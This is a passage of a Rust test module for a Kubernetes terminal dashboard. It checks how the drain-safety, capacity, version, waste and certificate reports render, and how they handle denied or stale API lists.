            drain_pod("web", "web", "n1", "ReplicaSet"),
            drain_pod("alone", "x", "n1", ""),
            drain_pod("db", "x", "n1", "StatefulSet"),
            drain_pod("agent", "x", "n1", "DaemonSet"),
        ];
        crate::app::apply_pods(&mut app, KindUpdate::Listed(pods));
        budgets(&mut app, KindUpdate::Listed(vec![web_budget()]));
        app
    }

    fn enter(app: &mut App) {
        use ratatui::crossterm::event::{KeyCode, KeyEvent, KeyModifiers};
        crate::app::handle_key(app, KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
    }

    // Both sizes; every row keeps its frame.
    fn both_show(app: &App, texts: &[&str]) {
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, app);
            for text in texts {
                assert!(rows.iter().any(|r| r.contains(text)), "{text}: {rows:#?}");
            }
        }
    }

    #[test]
    fn drain_safety_has_a_row_per_node_the_unsafe_ones_first() {
        let app = on_drain();
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            assert!(rows[1].contains(" 5 Analysis "));
            assert!(rows[3].starts_with(" ‹Drain safety›"));
            assert!(rows[4].starts_with("╭─ Drain safety · 2 nodes ─"));
            assert!(rows[5].starts_with("│   NODE PODS BLOCKED CAN MOVE FINISHED STAY "));
            assert!(rows[6].starts_with("│▶× n1   4    2       1        0        1    "));
            assert!(rows[7].starts_with("│ ✓ n0   0    0       0        0        0    "));
        }
        let command = "$ kubectl drain n1 --ignore-daemonsets --dry-run=client";
        let sentence = "× Not safe to drain now: 2 of its 4 pods block it.";
        both_show(&app, &[command, sentence, "j/k move"]);
        let wide = screen(120, 36, &app).join("\n");
        for fact in [
            "Budgets       lab/web allows no eviction right now (1 pod)",
            "On their own  1 pod has no controller: lab/alone",
            "Local data    none",
            "Stay          1 from DaemonSets",
        ] {
            assert!(wide.contains(fact), "{fact}");
        }
        assert!(!wide.contains("r try again"));
    }

    #[test]
    fn enter_shows_why_each_pod_of_the_node_stays_or_goes() {
        let mut app = on_drain();
        enter(&mut app);
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            assert!(rows[4].starts_with("╭─ Drain safety · n1 · 2 blocked "));
            for (row, text) in [
                (
                    6,
                    "│▶× lab       alone blocked  no controller: nothing starts it again",
                ),
                (
                    7,
                    "│ × lab       web   blocked  budget lab/web allows no eviction right now",
                ),
                (
                    8,
                    "│ ✓ lab       db    can move its controller starts a new one",
                ),
                (
                    9,
                    "│ · lab       agent stays    run by a DaemonSet: the drain leaves it",
                ),
            ] {
                assert!(rows[row].starts_with(text), "{}", rows[row]);
            }
        }
        both_show(
            &app,
            &[
                " esc back ─╯",
                "$ kubectl describe pod alone -n lab",
                "g/G first",
            ],
        );
        assert!(
            screen(120, 36, &app)[4].contains("· 2 blocked · 1 can move · 0 finished · 1 stay ─")
        );
        press(&mut app, 'j');
        both_show(&app, &["$ kubectl describe pdb web -n lab"]);
    }

    #[test]
    fn a_cordon_elsewhere_turns_can_move_into_waits_until_it_is_lifted() {
        let mut app = on_drain();
        crate::app::apply_nodes(&mut app, drain_nodes_listed(true));
        refresh_reports(&mut app);
        both_show(&app, &["│▶× n1   4    2       0        0        1    "]);
        enter(&mut app);
        both_show(
            &app,
            &["│ ◷ lab       db    waits   no other node can take its new pod"],
        );
        assert!(screen(120, 36, &app)[4].contains("· 2 blocked · 1 wait · 0 finished · 1 stay ─"));
        crate::app::apply_nodes(&mut app, drain_nodes_listed(false));
        refresh_reports(&mut app);
        both_show(
            &app,
            &["│ ✓ lab       db    can move its controller starts a new one"],
        );
    }

    #[test]
    fn a_node_without_pods_opens_with_a_word_and_not_an_empty_table() {
        let mut app = on_drain();
        press(&mut app, 'j');
        enter(&mut app);
        both_show(&app, &["No pod runs on this node.", "· n0 · 0 blocked"]);
    }

    #[test]
    fn a_long_pod_name_leaves_room_for_the_reason() {
        let mut app = on_drain();
        let long = "x".repeat(200);
        let pods = vec![drain_pod(&long, "web", "n1", "ReplicaSet")];
        crate::app::apply_pods(&mut app, KindUpdate::Listed(pods));
        refresh_reports(&mut app);
        enter(&mut app);
        both_show(&app, &["… blocked budget lab/web allows"]);
    }

    #[test]
    fn without_the_budgets_drain_safety_never_says_that_a_node_is_safe() {
        for (kind, note) in [
            (ApiFailure::Denied, "are denied (403: list + watch)"),
            (ApiFailure::Unreachable, "could not be read (refused)"),
            (ApiFailure::NotFound, "could not be read (404 Not Found)"),
            (
                ApiFailure::LoginExpired,
                "could not be read (login expired)",
            ),
        ] {
            let mut app = on_drain();
            app.width = 80;
            budgets(
                &mut app,
                KindUpdate::Failed(broken(kind.clone(), "refused")),
            );
            let note = format!("Note  PDBs {note}, so budgets");
            both_show(
                &app,
                &[
                    &note,
                    "│▶× n1   4    1       –        0        1 ",
                    "│ · n0   0    0       –        0        0 ",
                    "× Not safe to drain now: at least 1 of its 4 pods blocks it.",
                    "r try again",
                ],
            );
            let fact = if kind == ApiFailure::Denied {
                "Budgets       not checked: you may not list poddisruptionbudgets"
            } else {
                "Budgets       not checked: the list could not be read"
            };
            assert!(screen(120, 36, &app).join("\n").contains(fact));
            press(&mut app, 'j');
            both_show(&app, &["· Cannot tell: budgets could not be checked."]);
            press(&mut app, 'k');
            enter(&mut app);
            both_show(&app, &["db    not known budgets could not be"]);
            press(&mut app, 'r');
            assert!(app.drain.open.is_some());
            budgets(&mut app, KindUpdate::Listed(vec![web_budget()]));
            both_show(&app, &["db    can move"]);
        }
    }

    #[test]
    fn drain_safety_with_stale_pods_or_nodes_says_so_and_calls_no_node_safe() {
        for pods in [true, false] {
            let mut app = on_drain();
            let error = Some(broken(ApiFailure::Unreachable, "refused"));
            let what = if pods {
                app.pods_error = error;
                "Pods"
            } else {
                app.nodes_error = error;
                "Nodes"
            };
            press(&mut app, 'j');
            let note = format!("Note  {what} could not be read (refused), so this may be out");
            both_show(
                &app,
                &[
                    &note,
                    "│▶· n0 ",
                    "· Cannot tell: the pods or nodes are out of date.",
                ],
            );
        }
    }

    #[test]
    fn drain_safety_waits_for_all_three_lists() {
        let mut app = connected();
        press(&mut app, '5');
        let loading = ["Reading nodes, pods and budgets…", "◌ loading", "1-6 tabs"];
        both_show(&app, &loading);
        budgets(&mut app, KindUpdate::Listed(vec![]));
        crate::app::apply_pods(&mut app, KindUpdate::Listed(vec![]));
        refresh_reports(&mut app);
        both_show(&app, &loading);
        app.nodes_error = Some(broken(ApiFailure::Unreachable, "refused"));
        both_show(&app, &["The nodes could not be read.", "refused"]);
        crate::app::apply_nodes(&mut app, KindUpdate::Listed(vec![]));
        refresh_reports(&mut app);
        both_show(
            &app,
            &[
                "This cluster has no nodes.",
                "$ kubectl get nodes,pdb,pods -A",
            ],
        );
    }

    #[test]
    fn denied_nodes_or_pods_replace_the_drain_table() {
        let mut app = on_drain();
        app.nodes_error = Some(broken(ApiFailure::Denied, "nodes is forbidden"));
        app.drain.stale = true;
        refresh_reports(&mut app);
        both_show(
            &app,
            &[
                "─ You may not list nodes in the whole cluster ─",
                "nodes is forbidden",
                "$ kubectl auth can-i list nodes ",
                "1-6 tabs",
            ],
        );
        app.nodes_error = None;
        app.pods_error = Some(broken(ApiFailure::Denied, "pods is forbidden"));
        both_show(
            &app,
            &[
                "─ You may not list pods in all namespaces ─",
                "pods is forbidden",
            ],
        );
    }

    #[test]
    fn the_analysis_header_names_a_namespace_only_when_the_lists_are_limited_to_it() {
        let mut app = on_drain();
        app.scope = Some("shop".into());
        assert!(!screen(120, 36, &app)[0].contains("shop"));
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "shop".into(),
            reason: "denied".into(),
        });
        app.drain.stale = true;
        refresh_reports(&mut app);
        assert!(app.drain.nodes.is_empty());
        both_show(&app, &["─ You may not list pods in all namespaces ─"]);
        assert!(screen(120, 36, &app)[0].contains("scope: ns shop"));
        assert!(screen(120, 36, &app)[34].contains("can-i list pods --all-namespaces"));
    }

    fn right(app: &mut App) {
        use ratatui::crossterm::event::{KeyCode, KeyEvent, KeyModifiers};
        crate::app::handle_key(app, KeyEvent::new(KeyCode::Right, KeyModifiers::NONE));
    }

    // Every tab, report and kind, by the keys of the user. `answer` gives what the app asked for.
    fn every_view(app: &mut App, answer: &mut dyn FnMut(&mut App), look: &mut dyn FnMut(&mut App)) {
        use ratatui::crossterm::event::KeyCode::Left;
        for tab in ['1', '2', '3', '4'] {
            press(app, tab);
            answer(app);
            look(app);
        }
        press(app, '5');
        for report in crate::app::REPORTS {
            assert!(app.report == report);
            answer(app);
            look(app);
            right(app);
        }
        press(app, '6');
        for _ in crate::k8s::KINDS {
            press_key(app, Left);
        }
        for kind in crate::k8s::KINDS {
            assert_eq!(app.resources.kind, kind.id);
            answer(app);
            look(app);
            right(app);
        }
    }

    // `n0` has room, `n1` is almost out of CPU and has a container without limits.
    fn on_capacity() -> App {
        let mut app = connected();
        press(&mut app, '5');
        let node = |name: &str| {
            json!({"metadata": {"name": name}, "status": {"allocatable":
                {"cpu": "4", "memory": "8Gi", "pods": "110"}}})
        };
        let nodes = from_value(json!([node("n0"), node("n1")])).unwrap();
        crate::app::apply_nodes(&mut app, KindUpdate::Listed(nodes));
        let pod = |name: &str, node: &str, resources: k8s_openapi::serde_json::Value| {
            json!({"metadata": {"name": name, "namespace": "lab"}, "spec": {"nodeName": node,
                "containers": [{"name": "c", "resources": resources}]}})
        };
        let pods = json!([
            pod(
                "a",
                "n0",
                json!({"requests": {"cpu": "950m", "memory": "322Mi"},
                "limits": {"cpu": "2", "memory": "1Gi"}})
            ),
            pod("b", "n1", json!({"requests": {"cpu": "3800m"}}))
        ]);
        crate::app::apply_pods(&mut app, KindUpdate::Listed(from_value(pods).unwrap()));
        right(&mut app);
        refresh_reports(&mut app);
        app
    }

    #[test]
    fn capacity_has_a_row_per_node_the_fullest_first() {
        let mut app = on_capacity();
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            assert!(
                rows[3].starts_with("  Drain safety  ‹Capacity› "),
                "{}",
                rows[3]
            );
            assert!(rows[4].starts_with("╭─ Capacity · requested / allocatable · 2 nodes ─"));
            assert!(rows[5].starts_with("│   NODE CPU     CPU% MEMORY    MEM% PODS "));
            assert!(rows[6].starts_with("│▶◷ n1   3800m/4 95%  0/8Gi     0%   1/110"));
            assert!(rows[7].starts_with("│ ✓ n0   950m/4  23%  322Mi/8Gi 3%   1/110"));
        }
        let note = "Requested is what pods reserve, not what they use.";
        both_show(
            &app,
            &[
                note,
                "◷ Almost full: 95% of its CPU is requested.",
                "$ kubectl describe node n1 ",
                "←/→ report",
            ],
        );
        press(&mut app, 'j');
        both_show(
            &app,
            &["✓ Room left: 3050m CPU, 7.7Gi of memory and 109 pods."],
        );
        let wide = screen(120, 36, &app).join("\n");
        for text in [
            "PODS  CPU LIMITS MEMORY LIMITS",
            "1/110 2          1Gi ",
            "950m / 4 · 23%",
            "322Mi / 8Gi · 3%",
            "Limits      2 CPU (50%) · 1Gi of memory (12%)",
        ] {
            assert!(wide.contains(text), "{text}: {wide}");
        }
    }

    #[test]
    fn capacity_names_the_columns_a_narrow_screen_hides_and_cuts_a_long_node_name() {
        let mut app = on_capacity();
        for (length, name) in [(100, "x…"), (35, "xx ")] {
            app.capacity[0].node = "x".repeat(length);
            let rows = screen(80, 24, &app);
            assert!(rows[5].contains(" PODS "), "{}", rows[5]);
            assert!(rows[6].contains(name), "{}", rows[6]);
            assert!(rows[6].contains(" 1/110"), "{}", rows[6]);
            let note = "→ CPU LIMITS, MEMORY LIMITS: a wider";
            assert!(rows[8].contains(note), "{}", rows[8]);
        }
        assert!(!screen(120, 36, &app).join("\n").contains("→ CPU LIMITS"));
    }

    #[test]
    fn capacity_with_many_nodes_keeps_the_selected_row_and_the_hidden_columns_on_screen() {
        let mut app = on_capacity();
        let mut row = app.capacity.remove(0);
        row.node = "x".repeat(35);
        app.capacity = (0..40).map(|_| row.clone()).collect();
        press(&mut app, 'G');
        both_show(&app, &["│▶◷ xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx "]);
        let rows = screen(80, 24, &app);
        assert!(
            rows.iter()
                .any(|r| r.contains("→ CPU LIMITS, MEMORY LIMITS"))
        );
        assert!(!rows.iter().any(|r| r.contains("Requested is what")));
    }

    #[test]
    fn capacity_needs_the_nodes_and_pods_but_not_the_budgets() {
        let mut app = on_capacity();
        budgets(
            &mut app,
            KindUpdate::Failed(broken(ApiFailure::Denied, "x")),
        );
        assert!(!screen(120, 36, &app).join("\n").contains("PDBs"));
        assert!(!screen(120, 36, &app).join("\n").contains("r try again"));
        app.pods_error = Some(broken(ApiFailure::Unreachable, "refused"));
        both_show(
            &app,
            &[
                "Note  Pods could not be read (refused), so this may be out",
                "│▶· n1 ",
                "· Cannot tell: the pods or nodes are out of date.",
            ],
        );
        app.pods_error = Some(broken(ApiFailure::Denied, "pods is forbidden"));
        app.drain.stale = true;
        refresh_reports(&mut app);
        assert!(app.capacity.is_empty());
        both_show(
            &app,
            &[
                "─ You may not list pods in all namespaces ─",
                "$ kubectl auth can-i list pods --all-namespaces",
                "1-6 tabs",
            ],
        );
    }

    #[test]
    fn capacity_says_what_it_reads_and_that_there_are_no_nodes() {
        let mut app = connected();
        press(&mut app, '5');
        right(&mut app);
        both_show(
            &app,
            &[
                "─ Capacity ─",
                "Reading nodes and pods…",
                "◌ loading",
                "1-6 tabs",
            ],
        );
        crate::app::apply_nodes(&mut app, KindUpdate::Listed(vec![]));
        crate::app::apply_pods(&mut app, KindUpdate::Listed(vec![]));
        refresh_reports(&mut app);
        let texts = [
            "This cluster has no nodes.",
            "$ kubectl get nodes,pods -A",
            "● connected",
        ];
        both_show(&app, &texts);
    }

    fn version_nodes(versions: &[(&str, &str)]) -> Vec<k8s_openapi::api::core::v1::Node> {
        let node = |(name, version): &(&str, &str)| {
            let mut node = k8s_openapi::api::core::v1::Node::default();
            node.metadata.name = Some((*name).into());
            node.status.get_or_insert_default().node_info =
                Some(k8s_openapi::api::core::v1::NodeSystemInfo {
                    kubelet_version: (*version).into(),
                    ..Default::default()
                });
            node
        };
        versions.iter().map(node).collect()
    }

    // The pods are never read here: Versions needs only the nodes.
    fn on_versions(versions: &[(&str, &str)]) -> App {
        let mut app = connected();
        press(&mut app, '5');
        for _ in 0..3 {
            right(&mut app);
        }
        let nodes = KindUpdate::Listed(version_nodes(versions));
        crate::app::apply_nodes(&mut app, nodes);
        refresh_reports(&mut app);
        app
    }

    #[test]
    fn versions_has_a_row_per_node_the_unsupported_first() {
        let mut app = on_versions(&[("n0", "v1.37.0"), ("n1", "v1.33.2")]);
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            assert!(rows[3].contains("Waste  ‹Versions›"), "{}", rows[3]);
            assert!(rows[4].starts_with("╭─ Versions · API server v1.37.0 · 2 nodes ─"));
            assert!(rows[5].starts_with("│   NODE KUBELET COMPARED SUPPORTED "));
            assert!(rows[6].starts_with("│▶× n1   v1.33.2 4 older  no "));
            assert!(rows[7].starts_with("│ ✓ n0   v1.37.0 same     yes "));
        }
        both_show(
            &app,
            &[
                "× 4 minor versions older than the API server, which is not supported.",
                "$ kubectl version && kubectl get nodes ",
                "● connected",
                "←/→ report",
            ],
        );
        press(&mut app, 'j');
        both_show(&app, &["✓ Same version as the API server."]);
        let wide = screen(120, 36, &app).join("\n");
        let rule = "never newer";
        assert!(wide.contains("API server  v1.37.0") && wide.contains(rule));
        let keys = ("On Analysis".into(), vec!["← →".into()]);
        assert_eq!(help_group(&mut app), keys);
    }

    #[test]
    fn a_version_read_again_reaches_the_header_overview_and_versions() {
        let mut app = on_versions(&[("n0", "v1.38.0"), ("n1", "v1.34.0")]);
        both_show(
            &app,
            &[
                "▶× n0   v1.38.0 1 newer  no",
                " ✓ n1   v1.34.0 3 older  yes",
            ],
        );
        crate::app::apply_version(&mut app, "v1.38.0".into());
        refresh_reports(&mut app);
        both_show(
            &app,
            &[
                "Versions · API server v1.38.0 · 2 nodes",
                "× n1   v1.34.0 4 older  no",
                "✓ n0   v1.38.0 same     yes",
            ],
        );
        for (width, header) in [(80, "│ v1.38.0 "), (120, "kubernetes v1.38.0")] {
            assert!(screen(width, 36, &app)[0].contains(header));
        }
        press(&mut app, '1');
        let overview = screen(120, 36, &app)[1..].join("\n");
        assert!(overview.contains("v1.38.0") && !overview.contains("v1.37.0"));
    }

    #[test]
    fn versions_keeps_its_columns_beside_long_names_and_versions() {
        let long = format!("v1.37.0-{}", "y".repeat(200));
        let app = on_versions(&[(&"x".repeat(200), &long)]);
        both_show(
            &app,
            &["COMPARED   SUPPORTED", "x… v1.37.0-yy", "same minor yes"],
        );
    }

    #[test]
    fn versions_needs_the_nodes_and_no_pod() {
        let mut app = on_versions(&[("n1", "v1.38.0")]);
        app.pods_error = Some(broken(ApiFailure::Denied, "pods is forbidden"));
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "lab".into(),
            reason: "denied".into(),
        });
        app.drain.stale = true;
        refresh_reports(&mut app);
        both_show(&app, &["│▶× n1   v1.38.0 1 newer  no"]);
        assert!(!screen(120, 36, &app).join("\n").contains("Note"));
        app.nodes_error = Some(broken(ApiFailure::Unreachable, "refused"));
        both_show(
            &app,
            &[
                "Note  Nodes could not be read (refused), so this may be out",
                "│▶· n1   v1.38.0 1 newer  –",
                "· Cannot tell: the nodes are out of date.",
            ],
        );
        app.nodes_error = Some(broken(ApiFailure::Denied, "nodes is forbidden"));
        app.drain.stale = true;
        refresh_reports(&mut app);
        both_show(
            &app,
            &[
                "─ You may not list nodes in the whole cluster ─",
                "so this report needs the nodes.",
                "$ kubectl auth can-i list nodes ",
            ],
        );
    }

    #[test]
    fn versions_says_what_it_reads_and_that_there_are_no_nodes() {
        let mut app = connected();
        press(&mut app, '5');
        for _ in 0..3 {
            right(&mut app);
        }
        both_show(&app, &["Reading nodes…", "◌ loading", "1-6 tabs"]);
        both_show(&on_versions(&[]), &["This cluster has no nodes."]);
    }

    fn waste_lists(app: &mut App, services: ReportUpdate, claims: ReportUpdate) {
        let id = app.reports.id;
        crate::app::apply_reports(app, id, services);
        crate::app::apply_reports(app, id, claims);
        refresh_reports(app);
    }

    fn services(update: KindUpdate<k8s_openapi::api::core::v1::Service>) -> ReportUpdate {
        ReportUpdate::Services(Box::new(update))
    }

    fn claims(phases: &[(&str, &str)]) -> ReportUpdate {
        let claim = |(name, phase): &(&str, &str)| {
            from_value(json!({"metadata": {"name": name, "namespace": "lab"},
                "status": {"phase": phase}}))
            .unwrap()
        };
        let listed = phases.iter().map(claim).collect();
        ReportUpdate::Pvcs(Box::new(KindUpdate::Listed(listed)))
    }

    fn ingresses(update: KindUpdate<k8s_openapi::api::networking::v1::Ingress>) -> ReportUpdate {
        ReportUpdate::Ingresses(Box::new(update))
    }

    // An Ingress `lab/dead-end` with one path per Service.
    fn dead_end(names: &[&str]) -> ReportUpdate {
        let path = |name: &&str| {
            json!({"path": format!("/{name}"), "pathType": "Prefix",
                "backend": {"service": {"name": name}}})
        };
        let paths: Vec<_> = names.iter().map(path).collect();
        let ingress = json!({"metadata": {"name": "dead-end", "namespace": "lab"},
            "spec": {"rules": [{"http": {"paths": paths}}]}});
        ingresses(KindUpdate::Listed(vec![from_value(ingress).unwrap()]))
    }

    // `lab/web` has a pod and `lab/orphan` none, and there is no Ingress; the nodes are never read.
    fn on_waste(phases: &[(&str, &str)], names: &[&str]) -> App {
        let mut app = connected();
        press(&mut app, '5');
        right(&mut app);
        right(&mut app);
        let pods = vec![drain_pod("web", "web", "n1", "ReplicaSet")];
        crate::app::apply_pods(&mut app, KindUpdate::Listed(pods));
        let service = |name: &&str| {
            from_value(json!({"metadata": {"name": name, "namespace": "lab"},
                "spec": {"selector": {"app": name}}}))
            .unwrap()
        };
        let listed = KindUpdate::Listed(names.iter().map(service).collect());
        let id = app.reports.id;
        crate::app::apply_reports(&mut app, id, ingresses(KindUpdate::Listed(vec![])));
        waste_lists(&mut app, services(listed), claims(phases));
        app
    }

    #[test]
    fn waste_has_a_row_per_object_with_its_command_and_what_to_do() {
        let phases = [("data", "Bound"), ("unbound", "Pending")];
        let mut app = on_waste(&phases, &["orphan", "web"]);
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            assert!(rows[3].starts_with("  Drain safety   Capacity  ‹Waste› "));
            assert!(rows[4].starts_with("╭─ Waste · all namespaces · 2 ─"));
            assert!(rows[5].starts_with("│   KIND    NAMESPACE NAME    WHY "));
            assert!(rows[6].starts_with("│▶◷ Service lab       orphan  no pod matches it, so"));
            assert!(rows[7].starts_with("│ ◷ PVC     lab       unbound no disk yet (Pending) "));
        }
        both_show(
            &app,
            &[
                "─ Service · lab/orphan ─",
                "◷ No pod matches it, so traffic sent to it goes nowhere.",
                "$ kubectl describe service orphan -n lab ",
                "←/→ report",
            ],
        );
        let advice = "What to do  Nothing if scaled to 0. Else fix its selector, or remove it.";
        for width in [80, 120] {
            let high = screen(width, 36, &app).join("\n");
            assert!(high.contains(advice), "{high}");
        }
        press(&mut app, 'j');
        both_show(
            &app,
            &[
                "◷ No disk yet (Pending).",
                "$ kubectl describe pvc unbound -n lab ",
            ],
        );
    }

    #[test]
    fn waste_has_a_row_for_each_path_of_an_ingress_that_leads_nowhere() {
        let mut app = on_waste(&[], &["orphan", "web"]);
        waste_lists(&mut app, dead_end(&["gone", "web", "orphan"]), claims(&[]));
        press(&mut app, 'g');
        both_show(
            &app,
            &[
                "─ Waste · all namespaces · 3 ─",
                "│▶× Ingress lab       dead-end Service gone does not exist; /gone sends",
                "│ ◷ Ingress lab       dead-end Service orphan matches no pod; /orphan",
                "│ ◷ Service lab       orphan",
                "─ Ingress · lab/dead-end ─",
                "× Service gone does not exist; /gone sends traffic to it.",
                "$ kubectl describe ingress dead-end -n lab",
            ],
        );
        let advice = "What to do  Point it at a Service that has pods, or remove it";
        let wide = screen(120, 36, &app).join("\n");
        assert!(wide.contains(advice), "{wide}");
        let denied = KindUpdate::Failed(broken(ApiFailure::Denied, "x"));
        waste_lists(&mut app, services(denied), claims(&[]));
        assert!(app.waste.is_empty(), "no path is dead without the Services");
        both_show(&app, &["0 claims checked."]);
    }

    #[test]
    fn a_long_host_leaves_the_fault_of_its_backend_in_sight() {
        let mut app = on_waste(&[], &[]);
        let rule = json!({"host": "payments.internal.example.com", "http": {"paths": [
            {"path": "/api/v1/transactions", "pathType": "Prefix",
                "backend": {"service": {"name": "transactions-api"}}}]}});
        let ingress = json!({"metadata": {"name": "pay", "namespace": "lab"},
            "spec": {"rules": [rule]}});
        let listed = KindUpdate::Listed(vec![from_value(ingress).unwrap()]);
        waste_lists(&mut app, ingresses(listed), claims(&[]));
        both_show(
            &app,
            &["× Service transactions-api does not exist; payments"],
        );
    }

    #[test]
    fn waste_without_the_ingresses_says_so() {
        let mut app = on_waste(&[], &["web"]);
        let denied = KindUpdate::Failed(broken(ApiFailure::Denied, "x"));
        waste_lists(&mut app, ingresses(denied), claims(&[]));
        both_show(
            &app,
            &[
                "Note  Ingresses are denied (403: list + watch), so they are not checked.",
                "Nothing found in what could be checked.",
                "1 Service and 0 claims checked.",
                "r try again",
            ],
        );
    }

    #[test]
    fn a_long_name_in_waste_leaves_room_for_the_reason() {
        let long = "x".repeat(200);
        let app = on_waste(&[(&long, "Pending")], &[]);
        both_show(&app, &["… no disk yet (Pending)"]);
    }

    #[test]
    fn waste_says_what_it_reads_and_when_nothing_is_wasted() {
        let mut app = connected();
        press(&mut app, '5');
        right(&mut app);
        right(&mut app);
        let loading = [
            "─ Waste ─",
            "Reading services, claims, ingresses and pods…",
            "Nothing is called wasted until this finishes",
            "◌ loading",
            "$ kubectl get services,pvc,ingress,pods -A",
        ];
        both_show(&app, &loading);
        crate::app::apply_pods(&mut app, KindUpdate::Listed(vec![]));
        refresh_reports(&mut app);
        both_show(&app, &loading);
        let empty = on_waste(&[("data", "Bound")], &["web"]);
        let texts = [
            "─ Waste · all namespaces · 0 ─",
            "✓ Nothing looks wasted",
            "1 Service, 1 claim and 0 Ingresses checked.",
            "1-6 tabs",
        ];
        both_show(&empty, &texts);
    }

    #[test]
    fn waste_without_a_list_says_so_and_never_that_nothing_is_wasted() {
        let denied = || KindUpdate::Failed(broken(ApiFailure::Denied, "x"));
        let mut app = on_waste(&[("a", "Pending")], &["orphan"]);
        waste_lists(&mut app, services(denied()), claims(&[("a", "Pending")]));
        let note = "Note  Services are denied (403: list + watch), so Services and Ingresses are";
        both_show(&app, &[note, "│▶◷ PVC", "r try again"]);
        waste_lists(&mut app, services(denied()), claims(&[]));
        both_show(
            &app,
            &[
                "Nothing found in what could be checked.",
                "0 claims checked.",
            ],
        );
        let failed = KindUpdate::Failed(broken(ApiFailure::Unreachable, "refused"));
        waste_lists(
            &mut app,
            services(denied()),
            ReportUpdate::Pvcs(Box::new(failed)),
        );
        let note = "Note  Claims could not be read (refused), so they are not checked.";
        both_show(
            &app,
            &[note, "Only evicted pods were looked for.", "r try again"],
        );
        let mut app = on_waste(&[], &[]);
        app.pods_error = Some(broken(ApiFailure::Unreachable, "refused"));
        app.nodes_error = Some(broken(ApiFailure::Unreachable, "refused"));
        both_show(
            &app,
            &[
                "Note  Pods could not be read",
                "Nothing found in what could be checked.",
            ],
        );
        assert!(!screen(120, 36, &app).join("\n").contains("Nodes could"));
    }

    #[test]
    fn waste_does_not_judge_a_service_by_pods_that_are_out_of_date() {
        let mut app = on_waste(&[], &["orphan"]);
        let failed = broken(ApiFailure::Unreachable, "refused");
        crate::app::apply_pods(&mut app, KindUpdate::Failed(failed));
        refresh_reports(&mut app);
        both_show(
            &app,
            &[
                "Note  Pods could not be read (refused), so this may be out",
                "│▶· Service lab       orphan no pod matched it when the pods were last read",
                "· No pod matched it when the pods were last read.",
            ],
        );
        assert!(
            !screen(120, 36, &app)
                .join("\n")
                .contains("remove the Service")
        );
        let pods = vec![drain_pod("web", "web", "n1", "ReplicaSet")];
        crate::app::apply_pods(&mut app, KindUpdate::Listed(pods));
        refresh_reports(&mut app);
        both_show(&app, &["│▶◷ Service lab       orphan no pod matches it"]);
    }

    #[test]
    fn waste_works_in_the_one_namespace_k8rs_may_read() {
        let mut app = on_waste(&[], &["orphan"]);
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "lab".into(),
            reason: "denied".into(),
        });
        app.nodes_error = Some(broken(ApiFailure::Denied, "nodes is forbidden"));
        app.drain.stale = true;
        refresh_reports(&mut app);
        both_show(&app, &["─ Waste · namespace lab · 1 ─", "│▶◷ Service"]);
        waste_lists(&mut app, services(KindUpdate::Listed(vec![])), claims(&[]));
        both_show(&app, &["$ kubectl get services,pvc,ingress,pods -n lab"]);
        app.pods_error = Some(broken(ApiFailure::Denied, "pods is forbidden"));
        app.drain.stale = true;
        refresh_reports(&mut app);
        both_show(
            &app,
            &[
                "─ You may not list pods in namespace lab ─",
                "A Service is judged by the pods behind it",
                "$ kubectl auth can-i list pods -n lab",
            ],
        );
    }

    fn csrs(update: KindUpdate<CertificateSigningRequest>) -> ReportUpdate {
        ReportUpdate::Csrs(Box::new(update))
    }

    fn cert_manager(update: KindUpdate<DynamicObject>) -> ReportUpdate {
        ReportUpdate::Certificates(Box::new(update))
    }

    fn pending(names: &[&str]) -> ReportUpdate {
        let csr = |name: &&str| {
            from_value(json!({"metadata": {"name": name},
                "spec": {"request": "", "username": "kubernetes-admin",
                    "signerName": "kubernetes.io/kube-apiserver-client"}}))
            .unwrap()
        };
        csrs(KindUpdate::Listed(names.iter().map(csr).collect()))
    }

    fn not_installed() -> ReportUpdate {
        cert_manager(KindUpdate::Failed(broken(ApiFailure::NotFound, "404")))
    }

    // Neither the nodes nor the pods are ever read here.
    fn on_certificates(lists: [ReportUpdate; 2]) -> App {
        let mut app = seeded();
        press(&mut app, '5');
        for _ in 0..4 {
            right(&mut app);
        }
        let id = app.reports.id;
        for list in lists {
            crate::app::apply_reports(&mut app, id, list);
        }
        refresh_reports(&mut app);
        app
    }

    #[test]
    fn certificates_shows_requests_kubeconfig_and_that_cert_manager_is_missing() {
        let mut app = on_certificates([pending(&["k8rs-pending"]), not_installed()]);
        both_show(
            &app,
            &[
                "─ Certificates · 3 ─",
                "  SOURCE     NAME               STATE          EXPIRES    AGE",
                "│▶◷ CSR        k8rs-pending       Pending        –          <unknown>",
                "│ ✓ kubeconfig client certificate 365 days left  2027-12-13 –",
                "│ ✓ kubeconfig cluster CA         3650 days left 2036-12-10 –",
                "│ · cert-manager is not installed ",
                "│   Control-plane certificates (kubeadm) are files on the control-plane node,",
                "on that node. ",
                "─ CSR · k8rs-pending ─",
                "◷ Waiting for approval: kubernetes-admin asks for a client certificate.",
                "$ kubectl describe csr k8rs-pending ",
            ],
        );
        let wide = screen(120, 36, &app).join("\n");
        assert!(wide.contains("Requester   kubernetes-admin") && !wide.contains("try again"));
        assert!(!wide.contains("Note"));
        press(&mut app, 'j');
        both_show(
            &app,
            &[
                "─ kubeconfig · client certificate ─",
                "✓ 365 days left; it expires on 20",
                "$ kubectl config view --minify ",
            ],
        );
    }

    // `waits` is one that nobody decided on; the raw name of `odd` has a character the row drops.
    fn on_requests() -> App {
        let csr = |name: &str, uid: Option<&str>, conditions: &[&str]| {
            let conditions: Vec<_> = conditions
                .iter()
                .map(|kind| json!({"type": kind, "status": "True"}))
                .collect();
            let csr = from_value(json!({"metadata": {"name": name, "uid": uid},
                "spec": {"request": "", "username": "helpdesk",
                    "signerName": "kubernetes.io/kube-apiserver-client"},
                "status": {"conditions": conditions}}))
            .unwrap();
            crate::k8s::slim_csr(&csr)
        };
        let list = csrs(KindUpdate::Listed(vec![
            csr("odd\u{1b}", Some("u-odd"), &[]),
            csr("no-uid", None, &[]),
            csr("waits", Some("u-waits"), &[]),
